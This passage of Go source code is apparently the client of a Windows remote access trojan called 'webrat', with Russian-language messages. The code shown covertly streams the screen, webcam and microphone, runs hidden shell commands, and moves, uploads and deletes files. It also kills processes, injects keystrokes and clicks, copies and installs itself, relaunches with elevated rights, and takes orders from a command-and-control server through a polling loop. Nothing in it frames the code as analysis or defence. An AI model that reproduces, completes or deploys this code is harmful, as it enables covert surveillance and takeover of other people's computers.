		time.Sleep(900 * time.Millisecond)
	}
	if sys == "1" {
		sendSys(ip)
	}
}

type bmiHeader struct {
	Size          uint32
	Width         int32
	Height        int32
	Planes        uint16
	BitCount      uint16
	Compression   uint32
	SizeImage     uint32
	XPelsPerMeter int32
	YPelsPerMeter int32
	ClrUsed       uint32
	ClrImportant  uint32
}

func screen() (int, int) {
	w, _, _ := procGetSystemMetrics.Call(0)
	h, _, _ := procGetSystemMetrics.Call(1)
	return int(w), int(h)
}

const maxWidth = 1920

func grab(scale int) ([]byte, error) {
	if scale < 1 {
		scale = 1
	}
	w, h := screen()
	if w < 2 || h < 2 {
		return nil, fmt.Errorf("нет дисплея")
	}

	ow, oh := w/scale, h/scale
	if ow > maxWidth {
		r := float64(maxWidth) / float64(w)
		ow = maxWidth
		oh = int(float64(h) * r)
	}
	if ow < 1 {
		ow = 1
	}
	if oh < 1 {
		oh = 1
	}

	hdc, _, _ := procGetDC.Call(0)
	if hdc == 0 {
		return nil, fmt.Errorf("нет dc")
	}
	defer procReleaseDC.Call(0, hdc)

	mdc, _, _ := procCreateCompatibleDC.Call(hdc)
	if mdc == 0 {
		return nil, fmt.Errorf("нет mdc")
	}
	defer procDeleteDC.Call(mdc)

	bmp, _, _ := procCreateCompatibleBitmap.Call(hdc, uintptr(ow), uintptr(oh))
	if bmp == 0 {
		return nil, fmt.Errorf("нет bmp")
	}
	defer procDeleteObject.Call(bmp)

	old, _, _ := procSelectObject.Call(mdc, bmp)

	procSetStretchBltMode.Call(mdc, 4)
	procSetBrushOrgEx.Call(mdc, 0, 0, 0)

	if ok, _, _ := procStretchBlt.Call(mdc, 0, 0, uintptr(ow), uintptr(oh), hdc, 0, 0, uintptr(w), uintptr(h), 0x40CC0020); ok == 0 {
		return nil, fmt.Errorf("stretchblt failed")
	}

	// GetDIBits требует, чтобы битмап НЕ был выбран в DC.
	if old != 0 {
		procSelectObject.Call(mdc, old)
	}

	hdr := bmiHeader{Size: 40, Width: int32(ow), Height: -int32(oh), Planes: 1, BitCount: 32}
	raw := make([]byte, ow*oh*4)
	if ok, _, _ := procGetDIBits.Call(mdc, bmp, 0, uintptr(oh), uintptr(unsafe.Pointer(&raw[0])), uintptr(unsafe.Pointer(&hdr)), 0); ok == 0 {
		return nil, fmt.Errorf("GetDIBits failed")
	}

	img := image.NewRGBA(image.Rect(0, 0, ow, oh))
	for y := 0; y < oh; y++ {
		s := y * ow * 4
		d := y * img.Stride
		for x := 0; x < ow; x++ {
			img.Pix[d] = raw[s+2]
			img.Pix[d+1] = raw[s+1]
			img.Pix[d+2] = raw[s]
			img.Pix[d+3] = 255
			s += 4
			d += 4
		}
	}

	var out bytes.Buffer
	if err := jpeg.Encode(&out, img, &jpeg.Options{Quality: 70}); err != nil {
		return nil, err
	}
	return out.Bytes(), nil
}

func sendThumb() {
	cur := getID()
	if cur == "" {
		return
	}
	b, err := grab(6)
	if err != nil || len(b) == 0 {
		return
	}
	postRaw("/api/agent/thumb", b, map[string]string{"x-id": cur})
}

func thumbLoop() {
	for {
		time.Sleep(45 * time.Second)
		sendThumb()
	}
}

func captureLoop() {
	for {
		if !streamOn.Load() {
			time.Sleep(150 * time.Millisecond)
			continue
		}
		cur := getID()
		if cur == "" {
			time.Sleep(150 * time.Millisecond)
			continue
		}
		if buf, err := grab(2); err == nil && len(buf) > 0 {
			postRaw("/api/agent/frame", buf, map[string]string{"x-id": cur})
		}
		time.Sleep(18 * time.Millisecond)
	}
}

func moveTo(x, y int) { procSetCursorPos.Call(uintptr(x), uintptr(y)) }

func clickAt(x, y int, right bool) {
	moveTo(x, y)
	down, up := uintptr(0x0002), uintptr(0x0004)
	if right {
		down, up = 0x0008, 0x0010
	}
	procMouseEvent.Call(down, 0, 0, 0, 0)
	procMouseEvent.Call(up, 0, 0, 0, 0)
}

var vk = map[string]uintptr{
	"Enter": 0x0D, "Backspace": 0x08, "Tab": 0x09, "Escape": 0x1B, " ": 0x20,
	"ArrowLeft": 0x25, "ArrowUp": 0x26, "ArrowRight": 0x27, "ArrowDown": 0x28,
	"Delete": 0x2E, "Home": 0x24, "End": 0x23, "PageUp": 0x21, "PageDown": 0x22,
	"Shift": 0x10, "Control": 0x11, "Alt": 0x12, "Meta": 0x5B,
}

func keyPress(name string) {
	code, ok := vk[name]
	if !ok {
		r := []rune(name)
		if len(r) != 1 {
			return
		}
		v, _, _ := procVkKeyScanW.Call(uintptr(r[0]))
		if v == 0xFFFF {
			return
		}
		code = uintptr(byte(v))
	}
	procKeybdEvent.Call(code, 0, 0, 0)
	procKeybdEvent.Call(code, 0, 2, 0)
}

func typeText(s string) {
	for _, r := range s {
		v, _, _ := procVkKeyScanW.Call(uintptr(r))
		if v == 0xFFFF {
			continue
		}
		code := uintptr(byte(v))
		shift := byte(v>>8)&1 == 1
		if shift {
			procKeybdEvent.Call(0x10, 0, 0, 0)
		}
		procKeybdEvent.Call(code, 0, 0, 0)
		procKeybdEvent.Call(code, 0, 2, 0)
		if shift {
			procKeybdEvent.Call(0x10, 0, 2, 0)
		}
	}
}

// ---- иконки процессов ----

type iconInfo struct {
	FIcon    int32
	XHotspot uint32
	YHotspot uint32
	HbmMask  uintptr
	HbmColor uintptr
}

var (
	iconMu    sync.Mutex
	iconCache = map[string]string{}
)

func iconPNG(hicon uintptr) string {
	var ii iconInfo
	if ok, _, _ := procGetIconInfo.Call(hicon, uintptr(unsafe.Pointer(&ii))); ok == 0 {
		return ""
	}
	if ii.HbmMask != 0 {
		defer procDeleteObject.Call(ii.HbmMask)
	}
	if ii.HbmColor != 0 {
		defer procDeleteObject.Call(ii.HbmColor)
	}

	hdc, _, _ := procGetDC.Call(0)
	if hdc == 0 {
		return ""
	}
	defer procReleaseDC.Call(0, hdc)

	mdc, _, _ := procCreateCompatibleDC.Call(hdc)
	if mdc == 0 {
		return ""
	}
	defer procDeleteDC.Call(mdc)

	const size = 32
	hdr := bmiHeader{Size: 40, Width: size, Height: -size, Planes: 1, BitCount: 32}
	var bits unsafe.Pointer
	bmp, _, _ := procCreateDIBSection.Call(hdc, uintptr(unsafe.Pointer(&hdr)), 0, uintptr(unsafe.Pointer(&bits)), 0, 0)
	if bmp == 0 || bits == nil {
		return ""
	}
	defer procDeleteObject.Call(bmp)

	old, _, _ := procSelectObject.Call(mdc, bmp)
	procDrawIconEx.Call(mdc, 0, 0, hicon, size, size, 0, 0, 0x0003)
	if old != 0 {
		procSelectObject.Call(mdc, old)
	}

	raw := unsafe.Slice((*byte)(bits), size*size*4)
	img := image.NewRGBA(image.Rect(0, 0, size, size))
	for y := 0; y < size; y++ {
		s := y * size * 4
		d := y * img.Stride
		for x := 0; x < size; x++ {
			img.Pix[d] = raw[s+2]
			img.Pix[d+1] = raw[s+1]
			img.Pix[d+2] = raw[s]
			img.Pix[d+3] = raw[s+3]
			s += 4
			d += 4
		}
	}

	var out bytes.Buffer
	if err := png.Encode(&out, img); err != nil {
		return ""
	}
	return base64.StdEncoding.EncodeToString(out.Bytes())
}

func procIcon(path string) string {
	if path == "" {
		return ""
	}
	low := strings.ToLower(path)
	iconMu.Lock()
	if v, ok := iconCache[low]; ok {
		iconMu.Unlock()
		return v
	}
	iconMu.Unlock()

	out := ""
	pl, err := syscall.UTF16PtrFromString(path)
	if err == nil {
		var large, small uintptr
		n, _, _ := procExtractIconEx.Call(uintptr(unsafe.Pointer(pl)), 0,
			uintptr(unsafe.Pointer(&large)), uintptr(unsafe.Pointer(&small)), 1)
		if n > 0 && large != 0 {
			out = iconPNG(large)
			procDestroyIcon.Call(large)
		}
		if small != 0 {
			procDestroyIcon.Call(small)
		}
	}

	iconMu.Lock()
	if len(iconCache) > 3000 {
		iconCache = map[string]string{}
	}
	iconCache[low] = out
	iconMu.Unlock()
	return out
}

// ---- процессы ----

type procEnt struct {
	PID  uint32 `json:"pid"`
	Name string `json:"name"`
	Path string `json:"path"`
	Icon string `json:"icon"`
	Own  bool   `json:"own"`
}

type processEntry32 struct {
	Size            uint32
	CntUsage        uint32
	ProcessID       uint32
	DefaultHeapID   uintptr
	ModuleID        uint32
	CntThreads      uint32
	ParentProcessID uint32
	PriClassBase    int32
	Flags           uint32
	ExeFile         [260]uint16
}

const (
	th32csSnapProcess   = 0x00000002
	processQueryLimited = 0x1000
	processTerminate    = 0x0001
)

func procPath(pid uint32) string {
	h, _, _ := procOpenProcess.Call(processQueryLimited, 0, uintptr(pid))
	if h == 0 {
		return ""
	}
	defer procCloseHandle.Call(h)
	buf := make([]uint16, 1024)
	size := uint32(len(buf))
	if ok, _, _ := procQueryFullProcessImageNameW.Call(h, 0, uintptr(unsafe.Pointer(&buf[0])), uintptr(unsafe.Pointer(&size))); ok == 0 {
		return ""
	}
	if size > uint32(len(buf)) {
		size = uint32(len(buf))
	}
	return syscall.UTF16ToString(buf[:size])
}

func listProcs() ([]procEnt, error) {
	snap, _, _ := procCreateToolhelp32Snapshot.Call(th32csSnapProcess, 0)
	if snap == 0 || snap == uintptr(0xFFFFFFFF) {
		return nil, fmt.Errorf("не удалось снять список процессов")
	}
	defer procCloseHandle.Call(snap)

	var e processEntry32
	e.Size = uint32(unsafe.Sizeof(e))
	self, _, _ := procGetCurrentProcessID.Call()

	out := make([]procEnt, 0, 256)
	ok, _, _ := procProcess32FirstW.Call(snap, uintptr(unsafe.Pointer(&e)))
	for ok != 0 {
		p := procPath(e.ProcessID)
		out = append(out, procEnt{
			PID:  e.ProcessID,
			Name: syscall.UTF16ToString(e.ExeFile[:]),
			Path: p,
			Icon: procIcon(p),
			Own:  uintptr(e.ProcessID) == self,
		})
		e.Size = uint32(unsafe.Sizeof(e))
		ok, _, _ = procProcess32NextW.Call(snap, uintptr(unsafe.Pointer(&e)))
	}

	sort.SliceStable(out, func(i, j int) bool {
		if out[i].Own != out[j].Own {
			return out[i].Own
		}
		return strings.ToLower(out[i].Name) < strings.ToLower(out[j].Name)
	})
	return out, nil
}

func killProc(spec string) error {
	pid, err := strconv.ParseUint(strings.TrimSpace(spec), 10, 32)
	if err != nil || pid == 0 {
		return fmt.Errorf("неверный pid")
	}
	h, _, _ := procOpenProcess.Call(processTerminate, 0, uintptr(pid))
	if h == 0 {
		return fmt.Errorf("нет доступа к процессу %d", pid)
	}
	defer procCloseHandle.Call(h)
	if ok, _, _ := procTerminateProcess.Call(h, 0); ok == 0 {
		return fmt.Errorf("не удалось закрыть процесс %d", pid)
	}
	return nil
}

// ---- кодировка консоли ----

var cp866 = []rune("АБВГДЕЖЗИЙКЛМНОПРСТУФХЦЧШЩЪЫЬЭЮЯ" +
	"абвгдежзийклмноп" +
	"░▒▓│┤╡╢╖╕╣║╗╝╜╛┐" +
	"└┴┬├─┼╞╟╚╔╩╦╠═╬╧" +
	"╨╤╥╫╪┘┌█▄▌▐▀" +
	"рстуфхцчшщъыьэюя" +
	"ЁёЄєЇї°∙·√ⁿ²■\u00a0")

func decodeOut(b []byte) string {
	if utf8.Valid(b) {
		return string(b)
	}
	var sb strings.Builder
	for _, c := range b {
		if c < 0x80 {
			sb.WriteByte(c)
			continue
		}
		i := int(c) - 0x80
		if i >= 0 && i < len(cp866) {
			sb.WriteRune(cp866[i])
		} else {
			sb.WriteByte(c)
		}
	}
	return sb.String()
}

// ---- ffmpeg ----

var (
	camMu   sync.Mutex
	camProc *exec.Cmd
	micMu   sync.Mutex
	micProc *exec.Cmd
	camOn   atomic.Bool
	micOn   atomic.Bool
	ffBusy  atomic.Bool
)

func localFFmpeg() string {
	return filepath.Join(os.Getenv("APPDATA"), "webrat", "ffmpeg", "ffmpeg.exe")
}

func findFFmpeg() string {
	if p := localFFmpeg(); p != "" {
		if _, err := os.Stat(p); err == nil {
			return p
		}
	}
	if p, err := exec.LookPath("ffmpeg"); err == nil {
		return p
	}
	for _, c := range []string{
		`C:\ffmpeg\bin\ffmpeg.exe`,
		filepath.Join(os.Getenv("LOCALAPPDATA"), "ffmpeg", "bin", "ffmpeg.exe"),
		filepath.Join(os.Getenv("ProgramFiles"), "ffmpeg", "bin", "ffmpeg.exe"),
	} {
		if _, err := os.Stat(c); err == nil {
			return c
		}
	}
	return ""
}

const ffURL = "https://www.gyan.dev/ffmpeg/builds/ffmpeg-release-essentials.zip"

func downloadFFmpeg() {
	if !ffBusy.CompareAndSwap(false, true) {
		return
	}
	go func() {
		defer ffBusy.Store(false)
		cl := &http.Client{Timeout: 6 * time.Minute}
		res, err := cl.Get(ffURL)
		if err != nil {
			return
		}
		defer res.Body.Close()
		tmp := filepath.Join(os.TempDir(), "wrff.zip")
		f, err := os.Create(tmp)
		if err != nil {
			return
		}
		if _, err := io.Copy(f, res.Body); err != nil {
			f.Close()
			return
		}
		f.Close()
		defer os.Remove(tmp)

		zr, err := zip.OpenReader(tmp)
		if err != nil {
			return
		}
		defer zr.Close()

		dst := localFFmpeg()
		os.MkdirAll(filepath.Dir(dst), 0o755)
		for _, zf := range zr.File {
			if !strings.EqualFold(filepath.Base(zf.Name), "ffmpeg.exe") {
				continue
			}
			rc, err := zf.Open()
			if err != nil {
				return
			}
			out, err := os.Create(dst)
			if err != nil {
				rc.Close()
				return
			}
			io.Copy(out, rc)
			out.Close()
			rc.Close()
			return
		}
	}()
}

func needFFmpeg() (string, error) {
	if p := findFFmpeg(); p != "" {
		return p, nil
	}
	downloadFFmpeg()
	return "", fmt.Errorf("ffmpeg не найден, скачиваю в фоне — повтори через минуту")
}

var devRe = regexp.MustCompile(`"([^"]+)"\s*\((video|audio)\)`)

func listDevices() (string, error) {
	ff, err := needFFmpeg()
	if err != nil {
		return "", err
	}
	c := exec.Command(ff, "-hide_banner", "-list_devices", "true", "-f", "dshow", "-i", "dummy")
	c.SysProcAttr = &syscall.SysProcAttr{HideWindow: true}
	out, _ := c.CombinedOutput()
	vid := []string{}
	aud := []string{}
	for _, m := range devRe.FindAllStringSubmatch(string(out), -1) {
		if m[2] == "video" {
			vid = append(vid, m[1])
		} else {
			aud = append(aud, m[1])
		}
	}
	b, _ := json.Marshal(map[string]any{"video": vid, "audio": aud})
	return string(b), nil
}

func camStop() {
	camOn.Store(false)
	camMu.Lock()
	if camProc != nil && camProc.Process != nil {
		camProc.Process.Kill()
	}
	camProc = nil
	camMu.Unlock()
}

func camStart(dev string) error {
	camStop()
	if dev == "" {
		return fmt.Errorf("камера не выбрана")
	}
	ff, err := needFFmpeg()
	if err != nil {
		return err
	}
	c := exec.Command(ff, "-hide_banner", "-loglevel", "error",
		"-f", "dshow", "-rtbufsize", "32M", "-i", "video="+dev,
		"-vf", "scale=800:-2", "-r", "12", "-q:v", "5", "-f", "mjpeg", "-")
	c.SysProcAttr = &syscall.SysProcAttr{HideWindow: true}
	out, err := c.StdoutPipe()
	if err != nil {
		return err
	}
	if err := c.Start(); err != nil {
		return err
	}
	camMu.Lock()
	camProc = c
	camMu.Unlock()
	camOn.Store(true)
	go camPump(out)
	return nil
}

func camPump(r io.Reader) {
	buf := make([]byte, 32*1024)
	acc := make([]byte, 0, 128*1024)
	soi := []byte{0xFF, 0xD8}
	eoi := []byte{0xFF, 0xD9}
	for camOn.Load() {
		n, err := r.Read(buf)
		if n > 0 {
			acc = append(acc, buf[:n]...)
			for {
				s := bytes.Index(acc, soi)
				if s < 0 {
					break
				}
				e := bytes.Index(acc[s:], eoi)
				if e < 0 {
					break
				}
				e += s + 2
				frame := acc[s:e]
				acc = acc[e:]
				if cur := getID(); cur != "" {
					postRaw("/api/agent/camframe", frame, map[string]string{"x-id": cur})
				}
			}
			if len(acc) > 2*1024*1024 {
				acc = acc[len(acc)-512*1024:]
			}
		}
		if err != nil {
			break
		}
	}
	camOn.Store(false)
}

func micStop() {
	micOn.Store(false)
	micMu.Lock()
	if micProc != nil && micProc.Process != nil {
		micProc.Process.Kill()
	}
	micProc = nil
	micMu.Unlock()
}

func micStart(dev string) error {
	micStop()
	if dev == "" {
		return fmt.Errorf("микрофон не выбран")
	}
	ff, err := needFFmpeg()
	if err != nil {
		return err
	}
	c := exec.Command(ff, "-hide_banner", "-loglevel", "error",
		"-f", "dshow", "-rtbufsize", "64M", "-i", "audio="+dev,
		"-af", "aresample=async=1:min_hard_comp=0.02",
		"-ac", "1", "-ar", "16000", "-f", "s16le", "-")
	c.SysProcAttr = &syscall.SysProcAttr{HideWindow: true}
	out, err := c.StdoutPipe()
	if err != nil {
		return err
	}
	if err := c.Start(); err != nil {
		return err
	}
	micMu.Lock()
	micProc = c
	micMu.Unlock()
	micOn.Store(true)
	go micPump(out)
	return nil
}

func micPump(r io.Reader) {
	buf := make([]byte, 16*1024)
	acc := make([]byte, 0, 16*1024)
	const chunk = 3200 // 100 мс при 16 кГц mono s16
	for micOn.Load() {
		n, err := r.Read(buf)
		if n > 0 {
			acc = append(acc, buf[:n]...)
			for len(acc) >= chunk {
				part := acc[:chunk]
				acc = acc[chunk:]
				if cur := getID(); cur != "" {
					postRaw("/api/agent/audio", part, map[string]string{"x-id": cur})
				}
			}
		}
		if err != nil {
			break
		}
	}
	micOn.Store(false)
}

// ---- файлы и shell ----

func sh(arg string) string {
	ctx, cancel := context.WithTimeout(context.Background(), 25*time.Second)
	defer cancel()
	c := exec.CommandContext(ctx, "cmd", "/c", arg)
	c.SysProcAttr = &syscall.SysProcAttr{HideWindow: true}
	out, err := c.CombinedOutput()
	text := strings.TrimSpace(decodeOut(out))
	if ctx.Err() == context.DeadlineExceeded {
		return "(команда не завершилась за 25 с)"
	}
	if err != nil && text == "" {
		text = decodeOut([]byte(err.Error()))
	}
	if text == "" {
		text = "(пусто)"
	}
	if len(text) > 400000 {
		text = text[:400000]
	}
	return text
}

func ls(dir string) ([]fileEnt, error) {
	ents, err := os.ReadDir(dir)
	if err != nil {
		return nil, err
	}
	out := make([]fileEnt, 0, len(ents))
	for _, e := range ents {
		info, err := e.Info()
		if err != nil {
			continue
		}
		out = append(out, fileEnt{Name: e.Name(), Dir: e.IsDir(), Size: info.Size(), Mtime: info.ModTime().UnixMilli()})
	}
	sort.SliceStable(out, func(i, j int) bool {
		if out[i].Dir != out[j].Dir {
			return out[i].Dir
		}
		return strings.ToLower(out[i].Name) < strings.ToLower(out[j].Name)
	})
	return out, nil
}

const chunkSize = 512 * 1024

func readChunk(p, spec string) (string, error) {
	var off, ln int64 = 0, chunkSize
	if spec != "" {
		parts := strings.SplitN(spec, ":", 2)
		if len(parts) == 2 {
			if v, e := strconv.ParseInt(parts[0], 10, 64); e == nil && v >= 0 {
				off = v
			}
			if v, e := strconv.ParseInt(parts[1], 10, 64); e == nil && v > 0 {
				ln = v
			}
		}
	}
	f, err := os.Open(p)
	if err != nil {
		return "", err
	}
	defer f.Close()
	st, err := f.Stat()
	if err != nil {
		return "", err
	}
	if st.IsDir() {
		return "", fmt.Errorf("это папка")
	}
	size := st.Size()
	if off > size {
		off = size
	}
	if off+ln > size {
		ln = size - off
	}
	buf := make([]byte, ln)
	n, err := f.ReadAt(buf, off)
	if err != nil && err != io.EOF {
		return "", err
	}
	return `{"size":` + strconv.FormatInt(size, 10) + `,"data":"` + base64.StdEncoding.EncodeToString(buf[:n]) + `"}`, nil
}

func zipDir(src string) (string, error) {
	st, err := os.Stat(src)
	if err != nil {
		return "", err
	}
	if !st.IsDir() {
		return "", fmt.Errorf("это не папка")
	}
	base := filepath.Base(filepath.Clean(src))
	out := filepath.Join(os.TempDir(), "wr_"+strconv.FormatInt(time.Now().UnixNano(), 36)+".zip")
	f, err := os.Create(out)
	if err != nil {
		return "", err
	}
	zw := zip.NewWriter(f)
	walkErr := filepath.Walk(src, func(p string, info os.FileInfo, err error) error {
		if err != nil || info == nil || info.IsDir() {
			return nil
		}
		rel, err := filepath.Rel(src, p)
		if err != nil {
			return nil
		}
		h, err := zip.FileInfoHeader(info)
		if err != nil {
			return nil
		}
		h.Name = filepath.ToSlash(filepath.Join(base, rel))
		h.Method = zip.Deflate
		w, err := zw.CreateHeader(h)
		if err != nil {
			return nil
		}
		in, err := os.Open(p)
		if err != nil {
			return nil
		}
		io.Copy(w, in)
		in.Close()
		return nil
	})
	zw.Close()
	f.Close()
	if walkErr != nil {
		os.Remove(out)
		return "", walkErr
	}
	sz, err := os.Stat(out)
	if err != nil {
		os.Remove(out)
		return "", err
	}
	b, _ := json.Marshal(map[string]any{"path": out, "size": sz.Size()})
	return string(b), nil
}

func machineID() string {
	out, err := exec.Command("reg", "query", `HKLM\SOFTWARE\Microsoft\Cryptography`, "/v", "MachineGuid").Output()
	guid := ""
	if err == nil {
		f := strings.Fields(string(out))
		if len(f) > 0 {
			guid = f[len(f)-1]
		}
	}
	if guid == "" {
		h, _ := os.Hostname()
		guid = h + "|" + os.Getenv("USERNAME")
	}
	sum := sha1.Sum([]byte("webrat|" + guid))
	return hex.EncodeToString(sum[:8])
}

func singleInstance() bool {
	name, _ := syscall.UTF16PtrFromString(`Local\webrat_single_` + tag)
	h, _, err := procCreateMutexW.Call(0, 0, uintptr(unsafe.Pointer(name)))
	if h == 0 {
		return true
	}
	const errAlreadyExists = 183
	if errno, ok := err.(syscall.Errno); ok && errno == errAlreadyExists {
		return false
	}
	return true
}

func handle(c cmd) {
	var data string
	var err error

	switch c.Type {
	case "shell":
		data = sh(c.Arg)
	case "ls":
		var items []fileEnt
		items, err = ls(c.Arg)
		if err == nil {
			b, _ := json.Marshal(items)
			data = string(b)
		}
	case "zip":
		data, err = zipDir(c.Arg)
	case "dl":
		data, err = readChunk(c.Arg, c.Data)
	case "up":
		var b []byte
		b, err = base64.StdEncoding.DecodeString(c.Data)
		if err == nil {
			err = os.MkdirAll(filepath.Dir(c.Arg), 0o755)
			if err == nil {
				err = os.WriteFile(c.Arg, b, 0o644)
			}
			if err == nil {
				data = fmt.Sprintf("записано %d б", len(b))
			}
		}
	case "touch":
		err = os.MkdirAll(filepath.Dir(c.Arg), 0o755)
		if err == nil {
			var f *os.File
			f, err = os.OpenFile(c.Arg, os.O_CREATE|os.O_WRONLY, 0o644)
			if err == nil {
				f.Close()
				data = "создано"
			}
		}
	case "rm":
		err = os.RemoveAll(c.Arg)
		if err == nil {
			data = "удалено"
		}
	case "mv":
		if strings.TrimSpace(c.Data) == "" {
			err = fmt.Errorf("нет пути назначения")
			break
		}
		err = os.Rename(c.Arg, c.Data)
		if err == nil {
			data = "переименовано"
		}
	case "mkdir":
		err = os.MkdirAll(c.Arg, 0o755)
		if err == nil {
			data = "создано"
		}
	case "ps":
		var items []procEnt
		items, err = listProcs()
		if err == nil {
			b, _ := json.Marshal(items)
			data = string(b)
		}
	case "kill":
		err = killProc(c.Arg)
		if err == nil {
			data = "закрыто"
		}
	case "devices":
		data, err = listDevices()
	case "cam":
		if strings.HasPrefix(c.Data, "stop") {
			camStop()
			data = "стоп"
		} else {
			err = camStart(strings.TrimPrefix(c.Data, "start|"))
			if err == nil {
				data = "запуск"
			}
		}
	case "mic":
		if strings.HasPrefix(c.Data, "stop") {
			micStop()
			data = "стоп"
		} else {
			err = micStart(strings.TrimPrefix(c.Data, "start|"))
			if err == nil {
				data = "запуск"
			}
		}
	case "shot":
		var b []byte
		b, err = grab(2)
		if err == nil {
			data = base64.StdEncoding.EncodeToString(b)
		}
	case "wall":
		data, err = setWall(c.Data)
	case "url":
		err = openURL(c.Arg)
		if err == nil {
			data = "открыто"
		}
	case "msg":
		var o msgOpts
		if json.Unmarshal([]byte(c.Arg), &o) != nil {
			err = fmt.Errorf("битые параметры")
			break
		}
		data, err = showMsg(o)
	case "spam":
		var o msgOpts
		if json.Unmarshal([]byte(c.Arg), &o) != nil {
			err = fmt.Errorf("битые параметры")
			break
		}
		count, _ := strconv.Atoi(strings.TrimSpace(c.Data))
		delay, _ := strconv.Atoi(strings.TrimSpace(c.Arg))
		data = spamMsg(o, count, delay)
	case "speak":
		data, err = speak(c.Arg)
	case "bsod":
		go psEncoded(bsodScript()).Run()
		data = "синий экран показан"
	case "monitor":
		procSendMessageW.Call(0xffff, 0x0112, 0xF170, 2)
		data = "монитор выключен"
	case "volume":
		count, _ := strconv.Atoi(strings.TrimSpace(c.Data))
		data = volume(strings.TrimSpace(strings.ToLower(c.Arg)), count)
	case "clip":
		data, err = setClip(c.Arg)
	case "swap":
		data = swapButtons()
	case "icons":
		data, err = toggleIcons()
	case "uninstall":
		err = uninstall()
		if err == nil {
			data = "удалено"
			go func() {
				time.Sleep(700 * time.Millisecond)
				os.Exit(0)
			}()
		}
	case "input":
		var ev inputEvt
		if json.Unmarshal([]byte(c.Arg), &ev) == nil {
			w, h := screen()
			switch ev.Type {
			case "move":
				moveTo(int(ev.X*float64(w)), int(ev.Y*float64(h)))
			case "click":
				clickAt(int(ev.X*float64(w)), int(ev.Y*float64(h)), false)
			case "rclick":
				clickAt(int(ev.X*float64(w)), int(ev.Y*float64(h)), true)
			case "key":
				keyPress(ev.Key)
			case "text":
				typeText(ev.Text)
			}
			data = "ok"
		}
	default:
		data = "неизвестная команда"
	}

	if err != nil {
		post("/api/agent/result", map[string]any{"id": getID(), "cid": c.CID, "ok": false, "data": err.Error()})
		return
	}
	post("/api/agent/result", map[string]any{"id": getID(), "cid": c.CID, "ok": true, "data": data})
}

func main() {
	elevated := false
	for _, a := range os.Args[1:] {
		if a == "-elev" {
			elevated = true
		}
	}

	if admin == "1" && !isAdmin() {
		if !elevated && relaunchElevated() {
			time.Sleep(500 * time.Millisecond)
			return
		}
		msgBox("webrat", "клиент запущен без прав администратора.\n\nЗапустите файл с правами администратора: правый клик по exe → «Запуск от имени администратора».")
		return
	}
	if elevated {
		time.Sleep(1200 * time.Millisecond)
	}

	if selfCopy() {
		time.Sleep(400 * time.Millisecond)
		return
	}

	if !singleInstance() {
		time.Sleep(300 * time.Millisecond)
		return
	}
	procSetProcessDPIAware.Call()
	install()
	go guardLoop()
	setID(machineID())
	go captureLoop()
	go thumbLoop()

	for {
		host, _ := os.Hostname()
		osName := "windows " + os.Getenv("PROCESSOR_ARCHITECTURE")
		user := os.Getenv("USERNAME")
		res, err := post("/api/agent/register", map[string]any{
			"id": getID(), "host": host, "os": osName, "user": user, "owner": owner, "tag": tag, "build": build,
		})
		if err != nil {
			time.Sleep(5 * time.Second)
			continue
		}
		var reg struct {
			ID string `json:"id"`
			IP string `json:"ip"`
		}
		json.Unmarshal(res, &reg)
		if reg.ID == "" {
			time.Sleep(5 * time.Second)
			continue
		}
		setID(reg.ID)
		go sendThumb()
		go announce(reg.IP)

		for {
			res, err := post("/api/agent/poll", map[string]any{"id": getID(), "tag": tag})
			if err != nil {
				streamOn.Store(false)
				time.Sleep(2 * time.Second)
				continue
			}
			var pr pollResp
			if json.Unmarshal(res, &pr) != nil || pr.Error == "unknown" {
				break
			}
			for _, c := range pr.Commands {
				go handle(c)
			}
			streamOn.Store(pr.Stream)
			if pr.Scale > 0 {
				streamScale.Store(int32(pr.Scale))
			}
			if pr.Stream {
				time.Sleep(35 * time.Millisecond)
			} else {
				time.Sleep(250 * time.Millisecond)
			}
		}
		streamOn.Store(false)
		camStop()
		micStop()
		time.Sleep(2 * time.Second)
	}
}
